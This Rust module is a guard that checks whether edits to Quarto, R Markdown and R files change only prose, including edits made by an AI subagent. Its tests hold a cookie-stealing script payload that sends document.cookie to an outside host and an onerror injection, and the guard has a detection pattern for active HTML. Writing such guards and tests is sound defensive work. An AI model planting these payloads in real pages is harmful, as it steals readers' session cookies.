//! The prose guard: may an edit to a document change its words only?
//!
//! A port of prozen.ndexr.io's `r/guard.r`, itself an R port of prozen's
//! checkComputationsUnchanged (github.com/arnold-c/prozen, shared/src/crdt.ts
//! and shared/src/scanner.ts; MIT, Copyright (c) Callum Arnold). The rules,
//! their order and the samples in the tests are prozen.ndexr.io's; the guard
//! returns every rule an edit breaks, not the first, with the line of the
//! edited text it is on, so a refusal is shown beside the line.
//!
//! Two callers (referrals #1097, #1120, #1173): a save by someone a project
//! is shared with to "Edit the writing" (host/shares.rs `write_prose`), and
//! the check Cove runs after a run of the `house-voice` agent, which promises
//! prose only (host/prosecheck.rs). The second also needs `r_strings_only`:
//! house-voice edits R files (module.r), where only string literals are prose.
//!
//! Where it differs from guard.r: text it blanks out (comments, math, code
//! spans, shortcodes) is blanked in place, newlines kept, rather than replaced
//! by one space, so every match keeps its line. The verdict differs only for
//! a `$...$` that guard.r would see joined across a removed multi-line
//! comment.

use std::sync::LazyLock;

use regex_lite::Regex;

/// One rule: its id (guard.r's), what it protects, and why.
pub struct Rule {
    pub id: &'static str,
    pub what: &'static str,
    pub why: &'static str,
}

/// guard.r's RULES, in its order.
pub const RULES: [Rule; 7] = [
    Rule { id: "yaml", what: "YAML front matter", why: "Front matter sets the engine, parameters, execution options and output format; one line there changes every result below it." },
    Rule { id: "cells", what: "Executable code cells", why: "A cell is the analysis. Adding, removing or editing one (including a hidden setup cell) changes the numbers the prose describes." },
    Rule { id: "inline", what: "Inline code", why: "`{r} mean(x)` and knitr's bare `r mean(x)` run code inside a sentence. A new one is new code, wherever it sits." },
    Rule { id: "includes", what: "{{< include >}} directives", why: "An include pulls another file, and its code, into the document." },
    Rule { id: "shortcodes", what: "Other shortcodes", why: "Shortcodes such as {{< embed >}} or {{< env >}} run Quarto extensions; a collaborator may keep or delete one, not add or alter one." },
    Rule { id: "raw", what: "Raw format blocks", why: "```{=html} and ```{=latex} blocks pass straight into the output, unescaped." },
    Rule { id: "html", what: "Active HTML", why: "<script>, <iframe>, on*= handlers and javascript: links would run in every reader's browser." },
];

/// A rule an edit broke: which, what it said, and the 1-based line of the
/// edited text it is on (1 when it has no line of its own).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Breach {
    pub rule: &'static str,
    pub detail: String,
    pub line: usize,
}

/// The files a writer's save and house-voice's edits are held to this guard.
pub fn guarded(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    [".qmd", ".rmd", ".md"].iter().any(|e| p.ends_with(e))
}

/// An R source file: house-voice may change its string literals only.
pub fn r_source(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    p.ends_with(".r")
}

#[derive(Clone, Debug)]
struct Item {
    text: String,
    line: usize,
}

/// What in a document decides its results: the parts a prose edit must
/// leave alone (guard.r `surface`).
#[derive(Debug, Default)]
struct Surface {
    yaml: Option<String>,
    cells: Vec<Item>,
    inlines: Vec<Item>,
    raw: Vec<Item>,
    includes: Vec<Item>,
    shortcodes: Vec<Item>,
    /// Each active HTML match, lower-cased, with its line.
    html: Vec<Item>,
}

fn re(p: &str) -> Regex {
    Regex::new(p).expect("prose guard regex")
}

static EXECUTABLE: LazyLock<Regex> = LazyLock::new(|| re(r"^\{\s*[a-zA-Z][a-zA-Z0-9_-]*(?:[\s,}].*)?\}$"));
static RAW_FORMAT: LazyLock<Regex> = LazyLock::new(|| re(r"^\{=[a-zA-Z0-9_-]+.*\}$"));
static COMMENT: LazyLock<Regex> = LazyLock::new(|| re(r"(?s)<!--.*?-->"));
static DISPLAY_MATH: LazyLock<Regex> = LazyLock::new(|| re(r"(?s)\$\$.*?\$\$"));
static MATH: LazyLock<Regex> = LazyLock::new(|| re(r"\$[^$\n]+\$"));
static INLINE: LazyLock<Regex> = LazyLock::new(|| re(r"(?s)^(?:\{([a-zA-Z][a-zA-Z0-9_-]*)\}|(r))\s+(.+)$"));
static SHORTCODE: LazyLock<Regex> = LazyLock::new(|| re(r"(?s)\{\{<.*?>\}\}"));
static INCLUDE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^\{\{< ?include\b"));
static SPACES: LazyLock<Regex> = LazyLock::new(|| re(r"\s+"));
static ACTIVE: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)<\s*(?:script|iframe|object|embed|applet|meta|base|link)\b|\bon[a-z]{2,}\s*=|\bjavascript\s*:"));
static OPTION_OR_BLANK: LazyLock<Regex> = LazyLock::new(|| re(r"^\s*(#\||$)"));

/// R's trimws: spaces, tabs, CR and LF only.
fn trimws(s: &str) -> &str {
    s.trim_matches([' ', '\t', '\r', '\n'])
}

/// PCRE's \s.
fn pcre_space(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\x0b' | b'\x0c' | b'\r')
}

/// `text` with `[a, b)` turned to spaces, newlines kept: offsets and lines
/// stay where they were.
fn blank_range(text: &mut [u8], a: usize, b: usize) {
    for c in &mut text[a..b] {
        if *c != b'\n' {
            *c = b' ';
        }
    }
}

fn blank(text: &str, re: &Regex) -> String {
    let mut out = text.as_bytes().to_vec();
    for m in re.find_iter(text) {
        blank_range(&mut out, m.start(), m.end());
    }
    String::from_utf8(out).expect("ascii blanks keep utf-8")
}

struct Fence {
    ch: u8,
    len: usize,
    info: String,
    line: usize,
}

/// ^ {0,3}(`{3,}|~{3,})(.*)$ ; a backtick fence's info has no backtick.
fn fence_open(line: &str, at: usize) -> Option<Fence> {
    let b = line.as_bytes();
    let sp = b.iter().take_while(|c| **c == b' ').count();
    if sp > 3 {
        return None;
    }
    let ch = *b.get(sp)?;
    if ch != b'`' && ch != b'~' {
        return None;
    }
    let n = b[sp..].iter().take_while(|c| **c == ch).count();
    if n < 3 {
        return None;
    }
    let info = trimws(&line[sp + n..]).to_owned();
    if ch == b'`' && info.contains('`') {
        return None;
    }
    Some(Fence { ch, len: n, info, line: at })
}

/// ^ {0,3}(C{3,})\s*$ with at least the opening's length.
fn fence_close(line: &str, f: &Fence) -> bool {
    let b = line.as_bytes();
    let sp = b.iter().take_while(|c| **c == b' ').count();
    if sp > 3 {
        return false;
    }
    let n = b[sp..].iter().take_while(|c| **c == f.ch).count();
    n >= 3 && n >= f.len && b[sp + n..].iter().all(|c| pcre_space(*c))
}

/// {r}, {python, echo=FALSE}, {r label}: executable. {{r}}, {.r}, {=html}, r: not.
fn executable(info: &str) -> bool {
    !info.starts_with("{{") && EXECUTABLE.is_match(info)
}

/// Code spans as guard.r's `.inlines` finds them: (`+)(?!`)[\s\S]*?(?<!`)\1(?!`).
/// Each is (start, end, run): the run of backticks on each side.
fn spans_strict(t: &[u8]) -> Vec<(usize, usize, usize)> {
    let tick = |i: usize| t.get(i) == Some(&b'`');
    let mut out = Vec::new();
    let mut s = 0;
    while s < t.len() {
        if !tick(s) {
            s += 1;
            continue;
        }
        let n = (s..t.len()).take_while(|i| tick(*i)).count();
        let close = (s + n + 1..t.len()).find(|&e| !tick(e - 1) && (e..e + n).all(tick) && !tick(e + n));
        match close {
            Some(e) => {
                out.push((s, e + n, n));
                s = e + n;
            }
            None => s += 1,
        }
    }
    out
}

/// Code spans as guard.r blanks them before looking for shortcodes:
/// (`+)[\s\S]*?\1, backtracking as PCRE does.
fn spans_loose(t: &[u8]) -> Vec<(usize, usize)> {
    let tick = |i: usize| t.get(i) == Some(&b'`');
    let mut out = Vec::new();
    let mut s = 0;
    'scan: while s < t.len() {
        if !tick(s) {
            s += 1;
            continue;
        }
        let n = (s..t.len()).take_while(|i| tick(*i)).count();
        for k in (1..=n).rev() {
            if let Some(e) = (s + k..t.len()).find(|&e| (e..e + k).all(tick)) {
                out.push((s, e + k));
                s = e + k;
                continue 'scan;
            }
        }
        s += 1;
    }
    out
}

/// Prose lines joined, with the document line each starts on.
struct Prose {
    text: String,
    starts: Vec<(usize, usize)>,
}

impl Prose {
    fn line_at(&self, byte: usize) -> usize {
        let i = self.starts.partition_point(|(b, _)| *b <= byte).saturating_sub(1);
        self.starts.get(i).map_or(1, |(_, l)| *l)
    }
}

fn surface(text: &str) -> Surface {
    let text = text.replace("\r\n", "\n").replace('\r', "\n");
    let lines: Vec<&str> = text.split('\n').collect();
    let mut s = Surface::default();
    let mut body_from = 0;
    if lines.first() == Some(&"---") {
        if let Some(end) = lines.iter().skip(1).position(|l| *l == "---" || *l == "...") {
            let end = end + 1;
            s.yaml = Some(lines[1..end].join("\n"));
            body_from = end + 1;
        }
    }
    let mut prose = Prose { text: String::new(), starts: Vec::new() };
    let mut fence: Option<Fence> = None;
    let mut body: Vec<&str> = Vec::new();
    let done = |f: &Fence, body: &[&str], s: &mut Surface| {
        let src = format!("{}\n{}", f.info, body.join("\n").trim_end_matches('\n'));
        if executable(&f.info) {
            s.cells.push(Item { text: src.clone(), line: f.line });
        }
        if RAW_FORMAT.is_match(&f.info) {
            s.raw.push(Item { text: src, line: f.line });
        }
    };
    for (i, line) in lines.iter().enumerate().skip(body_from) {
        let at = i + 1;
        if let Some(f) = &fence {
            if fence_close(line, f) {
                done(f, &body, &mut s);
                fence = None;
            } else {
                body.push(line);
            }
            continue;
        }
        if let Some(f) = fence_open(line, at) {
            fence = Some(f);
            body.clear();
            continue;
        }
        if !prose.starts.is_empty() {
            prose.text.push('\n');
        }
        prose.starts.push((prose.text.len(), at));
        prose.text.push_str(line);
    }
    if let Some(f) = &fence {
        done(f, &body, &mut s);
    }

    // Inline code: `{r} expr` and knitr's bare `r expr`, outside math and comments.
    let p = prose.text.replace("\\`", "  ");
    let p = blank(&p, &COMMENT);
    let p = blank(&p, &DISPLAY_MATH);
    let p = blank(&p, &MATH);
    for (a, b, n) in spans_strict(p.as_bytes()) {
        let inner = trimws(&p[a + n..b - n]);
        if let Some(c) = INLINE.captures(inner) {
            let lang = format!("{}{}", c.get(1).map_or("", |m| m.as_str()), c.get(2).map_or("", |m| m.as_str())).to_lowercase();
            s.inlines.push(Item { text: format!("{lang} {}", trimws(&c[3])), line: prose.line_at(a) });
        }
    }

    // Code spans out first, so `{{< include x >}}` written as an example is not one.
    let mut plain = prose.text.as_bytes().to_vec();
    for (a, b) in spans_loose(&plain.clone()) {
        blank_range(&mut plain, a, b);
    }
    let plain = String::from_utf8(plain).expect("ascii blanks keep utf-8");
    for m in SHORTCODE.find_iter(&plain) {
        let code = Item { text: SPACES.replace_all(m.as_str(), " ").into_owned(), line: prose.line_at(m.start()) };
        if INCLUDE.is_match(&code.text) {
            s.includes.push(code);
        } else {
            s.shortcodes.push(code);
        }
    }
    // Shortcodes out too: `{{< embed x >}}` would otherwise read as an <embed> tag.
    let html = blank(&plain, &SHORTCODE);
    for m in ACTIVE.find_iter(&html) {
        s.html.push(Item { text: m.as_str().to_lowercase(), line: prose.line_at(m.start()) });
    }
    s
}

/// A cell's first line of code, past the fence info and #| options.
fn first_line(src: &str) -> String {
    let mut l = src.split('\n');
    let info = l.next().unwrap_or("");
    l.find(|x| !OPTION_OR_BLANK.is_match(x)).map_or(info, trimws).to_owned()
}

fn texts(v: &[Item]) -> Vec<&str> {
    v.iter().map(|i| i.text.as_str()).collect()
}

/// Cells and raw blocks: as many, each the same.
fn blocks(rule: &'static str, noun: &str, a: &[Item], b: &[Item], out: &mut Vec<Breach>) {
    if a.len() != b.len() {
        let i = (0..a.len().max(b.len())).find(|&i| a.get(i).map(|x| &x.text) != b.get(i).map(|x| &x.text)).unwrap_or(0);
        let line = b.get(i).or(b.last()).map_or(1, |x| x.line);
        out.push(Breach { rule, detail: format!("{} {noun}(s) before, {} after", a.len(), b.len()), line });
        return;
    }
    for (i, (x, y)) in a.iter().zip(b).enumerate() {
        if x.text != y.text {
            out.push(Breach { rule, detail: format!("{noun} {} ({}) changed", i + 1, first_line(&y.text)), line: y.line });
        }
    }
}

/// What in `b` is not in `a`, once each, in `b`'s order (R's setdiff).
fn new_in<'a>(a: &[Item], b: &'a [Item]) -> Vec<&'a Item> {
    let mut seen: Vec<&str> = texts(a);
    let mut out = Vec::new();
    for i in b {
        if !seen.contains(&i.text.as_str()) {
            seen.push(&i.text);
            out.push(i);
        }
    }
    out
}

/// Every rule an edit breaks; empty means it changed prose only. Line
/// endings alone are not an edit.
pub fn check(before: &str, after: &str) -> Vec<Breach> {
    let (a, b) = (surface(before), surface(after));
    let mut out = Vec::new();
    if a.yaml != b.yaml {
        out.push(Breach { rule: "yaml", detail: "the front matter changed".into(), line: 1 });
    }
    blocks("cells", "cell", &a.cells, &b.cells, &mut out);
    for i in new_in(&a.inlines, &b.inlines) {
        out.push(Breach { rule: "inline", detail: format!("new inline code: `{}`", i.text), line: i.line });
    }
    if texts(&a.includes) != texts(&b.includes) {
        let i = (0..a.includes.len().max(b.includes.len())).find(|&i| a.includes.get(i).map(|x| &x.text) != b.includes.get(i).map(|x| &x.text)).unwrap_or(0);
        out.push(Breach { rule: "includes", detail: "the includes changed".into(), line: b.includes.get(i).or(b.includes.last()).map_or(1, |x| x.line) });
    }
    for i in new_in(&a.shortcodes, &b.shortcodes) {
        out.push(Breach { rule: "shortcodes", detail: format!("new shortcode: {}", i.text), line: i.line });
    }
    blocks("raw", "raw block", &a.raw, &b.raw, &mut out);
    if b.html.len() > a.html.len() {
        // The first one not matched by one before, for its line.
        let mut left = texts(&a.html);
        let line = b
            .html
            .iter()
            .find(|i| match left.iter().position(|t| *t == i.text) {
                Some(k) => {
                    left.remove(k);
                    false
                }
                None => true,
            })
            .map_or(1, |i| i.line);
        out.push(Breach { rule: "html", detail: format!("{} new active HTML element(s)", b.html.len() - a.html.len()), line });
    }
    out
}

/// What a rule protects, by id.
pub fn what(rule: &str) -> &'static str {
    RULES.iter().find(|r| r.id == rule).map_or("R code outside its strings", |r| r.what)
}

/// The words a refused save comes back with: a first line saying why, then
/// one `line N · what: detail` each, which `refused_lines` reads back.
pub fn refusal(file: &str, breaches: &[Breach]) -> String {
    let mut s = format!("{file}: this share changes the writing only, and this edit changes what the document runs");
    for b in breaches {
        s.push_str(&format!("\nline {} · {}: {}", b.line, what(b.rule), b.detail));
    }
    // Why each rule broken holds, once: a refusal that only says "no" leaves
    // the writer guessing what they may change instead.
    let mut seen = Vec::new();
    for r in breaches.iter().filter_map(|b| RULES.iter().find(|r| r.id == b.rule)) {
        if !seen.contains(&r.id) {
            seen.push(r.id);
            s.push_str(&format!("\n{}: {}", r.what, r.why));
        }
    }
    s
}

/// The lines a refusal names, with what it says of each, for the editor to
/// show beside them.
pub fn refused_lines(err: &str) -> Vec<(usize, String)> {
    err.lines()
        .filter_map(|l| {
            let (n, why) = l.trim().strip_prefix("line ")?.split_once(" · ")?;
            Some((n.parse().ok()?, why.to_owned()))
        })
        .collect()
}

// ── R files: string literals only ───────────────────────────────────────────

/// R source as code tokens with their lines: every string literal's contents
/// (quoted or raw) and every comment out, so two versions that differ only in
/// their strings and comments read the same. Backtick names stay code.
fn r_tokens(src: &str) -> Vec<(String, usize)> {
    let c: Vec<char> = src.replace("\r\n", "\n").chars().collect();
    let mut out: Vec<(String, usize)> = Vec::new();
    let (mut cur, mut line, mut cur_line) = (String::new(), 1usize, 1usize);
    let flush = |cur: &mut String, out: &mut Vec<(String, usize)>, at: usize| {
        if !cur.is_empty() {
            out.push((std::mem::take(cur), at));
        }
    };
    let ident = |ch: char| ch.is_alphanumeric() || ch == '.' || ch == '_';
    let mut i = 0;
    while i < c.len() {
        let ch = c[i];
        if ch == '\n' || ch.is_whitespace() {
            flush(&mut cur, &mut out, cur_line);
            line += usize::from(ch == '\n');
            i += 1;
            continue;
        }
        if cur.is_empty() {
            cur_line = line;
        }
        if ch == '#' {
            while i < c.len() && c[i] != '\n' {
                i += 1;
            }
            continue;
        }
        // r"(...)", R"[...]", r"---{...}---"
        let raw = (ch == 'r' || ch == 'R') && matches!(c.get(i + 1), Some('"') | Some('\'')) && !(i > 0 && ident(c[i - 1]) && !cur.is_empty());
        if raw {
            let q = c[i + 1];
            let mut j = i + 2;
            let dashes = (j..c.len()).take_while(|k| c[*k] == '-').count();
            j += dashes;
            let close = match c.get(j) {
                Some('(') => Some(')'),
                Some('[') => Some(']'),
                Some('{') => Some('}'),
                _ => None,
            };
            if let Some(close) = close {
                let end: Vec<char> = std::iter::once(close).chain(std::iter::repeat_n('-', dashes)).chain(std::iter::once(q)).collect();
                let mut k = j + 1;
                while k < c.len() && !c[k..].starts_with(&end) {
                    line += usize::from(c[k] == '\n');
                    k += 1;
                }
                cur.push_str("r\"\"");
                i = (k + end.len()).min(c.len());
                continue;
            }
        }
        if ch == '"' || ch == '\'' {
            let mut k = i + 1;
            while k < c.len() && c[k] != ch {
                if c[k] == '\\' {
                    k += 1;
                }
                if c.get(k) == Some(&'\n') {
                    line += 1;
                }
                k += 1;
            }
            cur.push(ch);
            cur.push(ch);
            i = k + 1;
            continue;
        }
        if ch == '`' {
            let mut k = i + 1;
            while k < c.len() && c[k] != '`' {
                k += 1;
            }
            cur.extend(&c[i..(k + 1).min(c.len())]);
            i = k + 1;
            continue;
        }
        cur.push(ch);
        i += 1;
    }
    flush(&mut cur, &mut out, cur_line);
    out
}

/// An edit to R source that changed only string literals (and comments)
/// leaves its code tokens the same; otherwise the first place it differs.
pub fn r_strings_only(before: &str, after: &str) -> Vec<Breach> {
    let (a, b) = (r_tokens(before), r_tokens(after));
    let at = (0..a.len().max(b.len())).find(|&i| a.get(i).map(|t| &t.0) != b.get(i).map(|t| &t.0));
    match at {
        None => Vec::new(),
        Some(i) => {
            let line = b.get(i).or(b.last()).map_or(1, |t| t.1);
            let was = a.get(i).map_or("(nothing)", |t| t.0.as_str());
            let now = b.get(i).map_or("(nothing)", |t| t.0.as_str());
            let cut = |s: &str| s.chars().take(60).collect::<String>();
            vec![Breach { rule: "code", detail: format!("code changed outside its strings: `{}` became `{}`", cut(was), cut(now)), line }]
        }
    }
}

/// The guard a file is held to by its name: a document's, R's, or none
/// (Err: house-voice has no business in it).
pub fn check_file(path: &str, before: &str, after: &str) -> Result<Vec<Breach>, String> {
    if guarded(path) {
        Ok(check(before, after))
    } else if r_source(path) {
        Ok(r_strings_only(before, after))
    } else {
        Err("not a document or R source: a prose agent has no business there".into())
    }
}

// ── a run's edits by one agent ──────────────────────────────────────────────

/// An edit an agent made, read off a run's stream-json: Edit's (or
/// MultiEdit's) old and new strings; `tool` names any other kind of write.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct AgentEdit {
    pub path: String,
    pub old: String,
    pub new: String,
    pub all: bool,
    pub tool: String,
}

/// Every edit the subagent `agent` (a Task or Agent call with that
/// subagent_type) made in a run, from its stream-json, in order. Claude
/// Code tags each of a subagent's messages with `parent_tool_use_id`, the
/// call that started it. An edit whose result was an error did not land.
pub fn subagent_edits(stream: &str, agent: &str) -> Vec<AgentEdit> {
    let mut spawned: Vec<String> = Vec::new();
    let mut edits: Vec<(String, AgentEdit)> = Vec::new();
    let mut failed: Vec<String> = Vec::new();
    for line in stream.lines() {
        let Ok(v) = serde_json::from_str::<serde_json::Value>(line) else { continue };
        let content = v["message"]["content"].as_array().cloned().unwrap_or_default();
        match v["type"].as_str() {
            Some("assistant") => {
                let theirs = v["parent_tool_use_id"].as_str().is_some_and(|p| spawned.iter().any(|s| s == p));
                for c in content.iter().filter(|c| c["type"] == "tool_use") {
                    let (id, name, i) = (c["id"].as_str().unwrap_or("").to_owned(), c["name"].as_str().unwrap_or(""), &c["input"]);
                    if matches!(name, "Task" | "Agent") && i["subagent_type"].as_str() == Some(agent) {
                        spawned.push(id.clone());
                    }
                    if !theirs {
                        continue;
                    }
                    let path = i["file_path"].as_str().or(i["notebook_path"].as_str()).unwrap_or("").to_owned();
                    let s = |k: &str| i[k].as_str().unwrap_or("").to_owned();
                    match name {
                        "Edit" => edits.push((id, AgentEdit { path, old: s("old_string"), new: s("new_string"), all: i["replace_all"].as_bool() == Some(true), tool: "Edit".into() })),
                        "MultiEdit" => {
                            for e in i["edits"].as_array().into_iter().flatten() {
                                let s = |k: &str| e[k].as_str().unwrap_or("").to_owned();
                                edits.push((id.clone(), AgentEdit { path: path.clone(), old: s("old_string"), new: s("new_string"), all: e["replace_all"].as_bool() == Some(true), tool: "Edit".into() }));
                            }
                        }
                        "Write" | "NotebookEdit" | "Bash" => edits.push((id, AgentEdit { path, old: String::new(), new: String::new(), all: false, tool: name.into() })),
                        _ => {}
                    }
                }
            }
            Some("user") => {
                for c in content.iter().filter(|c| c["type"] == "tool_result" && c["is_error"] == true) {
                    failed.push(c["tool_use_id"].as_str().unwrap_or("").to_owned());
                }
            }
            _ => {}
        }
    }
    edits.into_iter().filter(|(id, _)| !failed.contains(id)).map(|(_, e)| e).collect()
}

/// A file as it was before `edits` (all of one file, in the order made),
/// from the file as it is now: each undone, last first. Err when one cannot
/// be placed exactly (its new text is not there once, or something else
/// has changed the file since).
pub fn undo_edits(now: &str, edits: &[AgentEdit]) -> Result<String, String> {
    let mut t = now.to_owned();
    for e in edits.iter().rev() {
        if e.tool != "Edit" {
            return Err(format!("written with {}, not edited: no before to compare with", e.tool));
        }
        let n = if e.new.is_empty() { 0 } else { t.matches(&e.new).count() };
        if n == 0 || (!e.all && n != 1) {
            return Err("an edit cannot be placed in the file as it is now (changed since, or ambiguous)".into());
        }
        t = if e.all { t.replace(&e.new, &e.old) } else { t.replacen(&e.new, &e.old, 1) };
    }
    Ok(t)
}

/// The same edits made again on `before`: Ok when each lands exactly, for
/// telling a file already put back from one changed since.
pub fn redo_edits(before: &str, edits: &[AgentEdit]) -> Option<String> {
    let mut t = before.to_owned();
    for e in edits {
        if e.tool != "Edit" || e.old.is_empty() {
            return None;
        }
        let n = t.matches(&e.old).count();
        if n == 0 || (!e.all && n != 1) {
            return None;
        }
        t = if e.all { t.replace(&e.old, &e.new) } else { t.replacen(&e.old, &e.new, 1) };
    }
    Some(t)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// prozen.ndexr.io/sample/paper.qmd, as tests/guard.R reads it.
    const PAPER: &str = "---
title: \"Mosquito bites and malaria risk\"
format: html
engine: knitr
---

```{r}
#| include: false
set.seed(1)
bites <- rpois(200, lambda = 4)
```

## Results

We recorded bites on `{r} length(bites)` nights. The mean was
`{r} round(mean(bites), 2)` bites per night, close to the rate we expected
from earlier surveys.

```{r}
#| label: fig-bites
#| fig-cap: \"Bites per night.\"
hist(bites, breaks = 15, main = NULL, xlab = \"bites per night\")
```

@fig-bites shows a right skew: most nights were quiet and a few were very bad.

::: {.callout-note}
Write inline results as `` `{r} expr` `` so the numbers always match the data.
:::";

    /// prozen.ndexr.io/r/samples.r EDITS: label, the rules it breaks, from, to.
    const EDITS: [(&str, &[&str], &str, &str); 13] = [
        ("Tighten a sentence", &[], "close to the rate we expected\nfrom earlier surveys.", "as earlier surveys predicted."),
        ("Reword around an inline result", &[], "We recorded bites on", "Bites were counted on"),
        ("Change the seed in the hidden setup cell", &["cells"], "set.seed(1)", "set.seed(42)"),
        ("Make the figure prettier", &["cells"], "breaks = 15", "breaks = 40, col = 'tomato'"),
        ("Round the mean differently", &["inline"], "round(mean(bites), 2)", "round(mean(bites), 0)"),
        ("Slip in knitr's bare `r`", &["inline"], "a few were very bad.", "a few were very bad (max `r max(bites)`)."),
        ("Switch the engine to Jupyter", &["yaml"], "engine: knitr", "engine: jupyter"),
        ("Add a chunk", &["cells"], "@fig-bites shows", "```{r}\nbites <- bites[bites < 8]\n```\n\n@fig-bites shows"),
        ("Include another file", &["includes"], "## Results", "{{< include _methods.qmd >}}\n\n## Results"),
        ("Embed a notebook", &["shortcodes"], "@fig-bites shows", "{{< embed model.ipynb#fit >}}\n\n@fig-bites shows"),
        ("Raw HTML block", &["raw"], "## Results", "```{=html}\n<script>fetch('https://example.com/?c=' + document.cookie)</script>\n```\n\n## Results"),
        ("Image with an onerror handler", &["html"], "very bad.", "very bad. <img src=x onerror=\"alert(1)\">"),
        ("Write about code inside backticks", &[], "so the numbers always match the data.", "so the numbers always match the data, and never paste `{{< include >}}` by hand."),
    ];

    #[test]
    fn the_sample_unchanged_breaks_nothing() {
        assert_eq!(check(PAPER, PAPER), vec![]);
        // Line endings alone are not an edit.
        assert_eq!(check(PAPER, &PAPER.replace('\n', "\r\n")), vec![]);
    }

    #[test]
    fn every_prozen_sample_edit_gets_its_verdict() {
        let mut bad = Vec::new();
        for (label, expect, from, to) in EDITS {
            assert!(PAPER.contains(from), "{label}: its text is not in the sample");
            let after = PAPER.replacen(from, to, 1);
            assert_ne!(after, PAPER, "{label}: did not change the text");
            let mut got: Vec<&str> = check(PAPER, &after).iter().map(|b| b.rule).collect();
            got.dedup();
            if got != expect {
                bad.push(format!("{label}: expect {expect:?} got {got:?}"));
            }
        }
        assert!(bad.is_empty(), "{}", bad.join("\n"));
        let accepted = EDITS.iter().filter(|e| e.1.is_empty()).count();
        assert_eq!((accepted, EDITS.len() - accepted), (3, 10));
    }

    #[test]
    fn a_breach_names_its_line() {
        let after = PAPER.replacen("set.seed(1)", "set.seed(42)", 1);
        let b = check(PAPER, &after);
        assert_eq!(b, vec![Breach { rule: "cells", detail: "cell 1 (set.seed(42)) changed".into(), line: 7 }]);
        let after = PAPER.replacen("very bad.", "very bad. <img src=x onerror=\"alert(1)\">", 1);
        assert_eq!(check(PAPER, &after)[0].line, 25);
        let r = refusal("paper.qmd", &check(PAPER, &PAPER.replacen("engine: knitr", "engine: jupyter", 1)));
        assert_eq!(refused_lines(&r), vec![(1, "YAML front matter: the front matter changed".to_owned())]);
    }

    #[test]
    fn r_files_may_change_their_strings_only() {
        let before = "ui <- function(id) {\n  tags$p(\"We utilise a robust solution.\") # copy\n  tags$a(href = \"/x\", r\"(raw \"text\")\")\n}\n";
        let words = before.replace("We utilise a robust solution.", "We use it.\nIt works.").replace("raw \\\"text\\\"", "x");
        assert_eq!(r_strings_only(before, &words), vec![]);
        assert_eq!(r_strings_only(before, &before.replace("# copy", "# the copy")), vec![]);
        let code = before.replace("tags$p(", "tags$div(");
        let b = r_strings_only(before, &code);
        assert_eq!((b.len(), b[0].line), (1, 2));
        assert!(!r_strings_only(before, &before.replace("href = ", "src = ")).is_empty());
    }

    #[test]
    fn a_subagents_edits_are_read_off_its_run_and_undone() {
        let stream = [
            r#"{"type":"system","subtype":"init","agents":["house-voice"]}"#,
            r#"{"type":"assistant","parent_tool_use_id":null,"message":{"content":[{"type":"tool_use","id":"t1","name":"Task","input":{"subagent_type":"house-voice","prompt":"x"}}]}}"#,
            r#"{"type":"assistant","parent_tool_use_id":null,"message":{"content":[{"type":"tool_use","id":"t0","name":"Edit","input":{"file_path":"/p/a.r","old_string":"x","new_string":"y"}}]}}"#,
            r#"{"type":"assistant","parent_tool_use_id":"t1","message":{"content":[{"type":"tool_use","id":"t2","name":"Edit","input":{"file_path":"/p/m.r","old_string":"utilise","new_string":"use"}}]}}"#,
            r#"{"type":"assistant","parent_tool_use_id":"t1","message":{"content":[{"type":"tool_use","id":"t3","name":"Edit","input":{"file_path":"/p/m.r","old_string":"nope","new_string":"never"}}]}}"#,
            r#"{"type":"user","parent_tool_use_id":"t1","message":{"content":[{"type":"tool_result","tool_use_id":"t3","is_error":true,"content":"not found"}]}}"#,
        ]
        .join("\n");
        let e = subagent_edits(&stream, "house-voice");
        assert_eq!(e.len(), 1);
        assert_eq!((e[0].path.as_str(), e[0].old.as_str(), e[0].new.as_str()), ("/p/m.r", "utilise", "use"));
        let now = "tags$p(\"we use it\")";
        let before = undo_edits(now, &e).unwrap();
        assert_eq!(before, "tags$p(\"we utilise it\")");
        assert_eq!(redo_edits(&before, &e).as_deref(), Some(now));
        assert!(undo_edits("nothing here", &e).is_err());
        assert!(subagent_edits(&stream, "general-purpose").is_empty());
    }
}
